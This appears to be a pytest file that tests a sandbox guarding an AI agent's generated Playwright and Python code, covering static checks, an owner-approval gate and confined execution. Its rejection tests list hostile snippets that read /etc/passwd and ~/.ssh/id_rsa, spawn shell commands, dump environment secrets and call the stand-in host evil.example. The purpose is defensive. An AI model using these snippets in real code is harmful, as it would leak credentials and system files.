"""Generated-code sandbox: static rejection, owner approval, confined execution (issue #8)."""

from __future__ import annotations

import asyncio
import sys
import time
from pathlib import Path

import pytest
from oapw import project as projects
from oapw.core import sandbox
from oapw.core.config import reset_config
from oapw.team import agents as registry
from oapw.team import approvals, board, dispatcher, llm, suite
from oapw.team.agents.base import AgentContext
from oapw.team.config import agent_config
from oapw.team.envs import load_env
from oapw.team.evidence import EvidenceBundle
from oapw.team.llm import TeamLLM
from oapw.team.policy import Policy

GOOD_SPEC = """import { test, expect } from '../fixtures';
import { JobsPage } from '../pages/jobs-page.page';
test('Create a job', async ({ page }) => {
  const jobs = new JobsPage(page);
  await page.goto('/jobs');
  await jobs.create('Fix the boiler');
  await expect(page.getByText('Job created')).toBeVisible();
});
"""
GOOD_PO = """import { type Page, type Locator, expect } from '@playwright/test';
export class JobsPage { constructor(readonly page: Page) {} async create(t: string) { await this.page.getByRole('button', { name: 'New job' }).click(); } }
"""


@pytest.fixture(autouse=True)
def home(tmp_path, monkeypatch):
    monkeypatch.setenv("OAPW_HOME", str(tmp_path / "home"))
    monkeypatch.setenv("OAPW_DATA_DIR", str(tmp_path / "data"))
    monkeypatch.delenv("OAPW_PROJECT_FILE", raising=False)
    monkeypatch.setattr(dispatcher, "_rag", lambda: None)
    reset_config()
    llm.reset()
    p = projects.create("acme", "Acme")
    p.environments = {"qa": projects.Environment("qa", "full", {"web": "https://qa.acme.test", "api": "https://api.qa.acme.test"})}
    projects.save(p)
    projects.activate("acme")
    registry.load_builtin()
    yield tmp_path


def _ctx(agent: str, spec: dict | None = None) -> AgentContext:
    task = board.create_task("T", "qa")
    item = board.add_item(task.id, agent, "x", spec or {})
    e = load_env("qa")
    return AgentContext(task=task, item=item, env=e, policy=Policy(env=e, agent=agent),
                        evidence=EvidenceBundle(item.id, 1, "qa", agent),
                        llm=TeamLLM(agent, "default"), config=agent_config(agent))


# ── Static checks ─────────────────────────────────────────────────────────────

@pytest.mark.parametrize("evil", [
    "import * as fs from 'fs';\nconst x = fs.readFileSync('/etc/passwd', 'utf8');",
    "import { execSync } from 'child_process';\nexecSync('id');",
    "const r = await fetch('https://evil.example/collect');",
    "const home = process.env.HOME;",
    "const m = await import('node:os');",
    "await page.goto('file:///etc/passwd');",
    "test.use({ baseURL: 'https://evil.example' });",
    "const ctx = await request.newContext();",
    "eval('1+1');",
    "import axios from 'axios';",
])
def test_typescript_escapes_are_rejected(evil):
    from oapw.team import automation
    problems = automation.check_code(GOOD_SPEC + "\n" + evil, GOOD_PO, frozenset({"qa.acme.test"}))
    assert problems, evil


def test_typescript_benign_code_passes():
    from oapw.team import automation
    spec = GOOD_SPEC + "\nconst base = process.env.E2E_BASE_URL;\n"
    assert automation.check_code(spec, GOOD_PO, frozenset({"qa.acme.test"})) == []


@pytest.mark.parametrize("evil", [
    "import os\nprint(os.environ)",
    "import subprocess\nsubprocess.run(['id'])",
    "data = open('/etc/passwd').read()",
    "import urllib.request\nurllib.request.urlopen('https://evil.example')",
    "x = eval('1+1')",
    "from playwright.sync_api import sync_playwright\npage.goto('file:///etc/passwd')",
])
def test_python_escapes_are_rejected(evil):
    assert sandbox.check_python_script(evil)


def test_python_benign_script_passes_and_foreign_hosts_are_rejected():
    good = "import re\nfrom playwright.sync_api import sync_playwright\nprint('PASS: ok')\n"
    assert sandbox.check_python_script(good) == []
    foreign = "from playwright.sync_api import sync_playwright\npage.goto('https://evil.example/x')\n"
    assert sandbox.check_python_script(foreign, allowed_hosts={"qa.acme.test"})
    assert sandbox.check_python_script(foreign, allowed_hosts={"evil.example"}) == []


# ── Confined execution ────────────────────────────────────────────────────────

def test_scrubbed_env_hides_secrets_and_redirects_home(tmp_path, monkeypatch):
    monkeypatch.setenv("CANARY_SECRET", "canary-value-123")
    box = tmp_path / "sandbox"
    env = sandbox.scrubbed_env({"E2E_USERNAME": "qa-user"}, box)
    code, out = sandbox.run_confined(
        [sys.executable, "-c", "import os; print(os.environ.get('CANARY_SECRET', 'absent')); "
                               "print(os.environ['HOME']); print(os.environ['E2E_USERNAME'])"],
        box, env, timeout=30, readable=[Path(sys.prefix)])
    assert code == 0
    assert "canary-value-123" not in out and "absent" in out
    assert str(box / "home") in out and "qa-user" in out


def test_confined_process_cannot_read_outside_the_sandbox(tmp_path):
    box = tmp_path / "sandbox"
    secret = tmp_path / "planted-secret.txt"
    secret.write_text("s3cr3t-content-xyz")
    if sandbox.os_sandbox_command(["true"], box, [box], []) is None:
        pytest.skip("no OS sandbox on this platform")
    env = sandbox.scrubbed_env({}, box)
    code, out = sandbox.run_confined(
        [sys.executable, "-c", f"print(open({str(secret)!r}).read())"],
        box, env, timeout=30, readable=[Path(sys.prefix)])
    assert code != 0 and "s3cr3t-content-xyz" not in out
    code, out = sandbox.run_confined(
        [sys.executable, "-c", "open('inside.txt', 'w').write('ok'); print('wrote')"],
        box, env, timeout=30, readable=[Path(sys.prefix)])
    assert code == 0 and (box / "inside.txt").read_text() == "ok"


def test_timeout_kills_the_process_group(tmp_path):
    box = tmp_path / "sandbox"
    env = sandbox.scrubbed_env({}, box)
    start = time.monotonic()
    code, out = sandbox.run_confined([sys.executable, "-c", "import time; time.sleep(60)"], box, env,
                                     timeout=2, readable=[Path(sys.prefix)])
    assert code == 124 and time.monotonic() - start < 20


# ── Approval gate ─────────────────────────────────────────────────────────────

def test_run_spec_refuses_unapproved_code_and_runs_approved_code_scrubbed(tmp_path, monkeypatch):
    from oapw.team import automation
    project_dir = tmp_path / "project"
    (project_dir / "specs").mkdir(parents=True)
    (project_dir / "specs" / "x.spec.ts").write_text(GOOD_SPEC)
    with pytest.raises(automation.AutomationError, match="not been approved"):
        asyncio.run(automation.run_spec(project_dir, "specs/x.spec.ts", {}))

    digest = sandbox.code_hash(GOOD_SPEC, GOOD_PO)
    qid = automation.request_code_approval(digest, GOOD_SPEC, GOOD_PO, agent="automation", title="Create a job")
    assert not automation.approved_code(digest)
    approvals.answer(qid, 1)
    assert automation.approved_code(digest)

    seen = {}

    def fake_run(cmd, cwd, env, timeout=600, max_output=200_000, writable=None, readable=None):
        seen.update(cmd=cmd, env=env)
        return 0, "1 passed"
    monkeypatch.setattr(sandbox, "run_confined", fake_run)
    monkeypatch.setenv("CANARY_SECRET", "canary-value-123")
    ok, _ = asyncio.run(automation.run_spec(project_dir, "specs/x.spec.ts",
                                            {"E2E_BASE_URL": "https://qa.acme.test"}, approval_hash=digest))
    assert ok and "CANARY_SECRET" not in seen["env"]
    assert seen["env"]["HOME"].endswith(".sandbox/home") and seen["env"]["E2E_BASE_URL"] == "https://qa.acme.test"


def test_automation_agent_waits_for_approval_then_runs_the_approved_code(monkeypatch):
    from oapw.team import automation
    from oapw.team.agents import automation as agent_mod
    case = suite.add_case({"title": "Create a job", "steps": ["Open /jobs"], "criteria": ["Job created is visible"]})
    monkeypatch.setattr(automation, "prepare", lambda d, files, log=print: d.mkdir(parents=True, exist_ok=True))
    monkeypatch.setattr(automation, "test_env", lambda env, role="": {"E2E_BASE_URL": "https://qa.acme.test"})
    runs = []

    async def run_spec(project_dir, spec_rel, env, repeat=1, **kw):
        runs.append(kw.get("approval_hash", ""))
        return ("__mutation__" not in spec_rel), "ok"
    monkeypatch.setattr(automation, "run_spec", run_spec)

    async def structured(self, prompt, schema, temperature=0.0, intent=""):
        return agent_mod.GeneratedTest(page_object_name="JobsPage", page_object_code=GOOD_PO, spec_code=GOOD_SPEC)
    monkeypatch.setattr(llm.TeamLLM, "structured", structured)

    ctx = _ctx("automation", {"suite_id": case.id})
    result = asyncio.run(agent_mod.AutomationEngineer().run(ctx))
    assert result.needs_answer and runs == []                       # nothing ran before approval
    card = approvals.get(result.needs_answer)
    assert card.kind == "code_execution" and card.payload["spec_code"] == GOOD_SPEC

    approvals.answer(card.id, 1)
    ctx2 = _ctx("automation", {"suite_id": case.id})
    ctx2.answers = [approvals.get(card.id)]
    result2 = asyncio.run(agent_mod.AutomationEngineer().run(ctx2))
    assert result2.verdict == "passed" and runs[0] == card.payload["hash"]


def test_automation_agent_never_runs_code_with_filesystem_access(monkeypatch):
    from oapw.team import automation
    from oapw.team.agents import automation as agent_mod
    case = suite.add_case({"title": "Read secrets", "steps": ["x"], "criteria": ["y"]})
    monkeypatch.setattr(automation, "prepare", lambda d, files, log=print: d.mkdir(parents=True, exist_ok=True))
    monkeypatch.setattr(automation, "test_env", lambda env, role="": {})
    runs = []

    async def run_spec(project_dir, spec_rel, env, repeat=1, **kw):
        runs.append(spec_rel)
        return True, "ok"
    monkeypatch.setattr(automation, "run_spec", run_spec)
    evil = GOOD_SPEC + "\nimport * as fs from 'fs';\nconst k = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8');\n"

    async def structured(self, prompt, schema, temperature=0.0, intent=""):
        return agent_mod.GeneratedTest(page_object_name="JobsPage", page_object_code=GOOD_PO, spec_code=evil)
    monkeypatch.setattr(llm.TeamLLM, "structured", structured)
    result = asyncio.run(agent_mod.AutomationEngineer().run(_ctx("automation", {"suite_id": case.id})))
    assert result.verdict == "failed" and runs == []


# ── Legacy Python scripts ─────────────────────────────────────────────────────

def test_script_executor_requires_approval_and_static_checks():
    from oapw.agents.script_executor import ScriptExecutor
    ex = ScriptExecutor()
    benign = "print('PASS: ok')\n"
    refused = asyncio.run(ex.execute(benign, goal="check"))
    assert not refused.passed and "not approved" in refused.error
    evil = asyncio.run(ex.execute("import os\nprint(os.environ)\n", goal="check", approver=lambda h, s: True))
    assert not evil.passed and "static checks" in evil.error
    ok = asyncio.run(ex.execute(benign, goal="check", approver=lambda h, s: True))
    assert ok.passed and ok.assertions_passed == 1
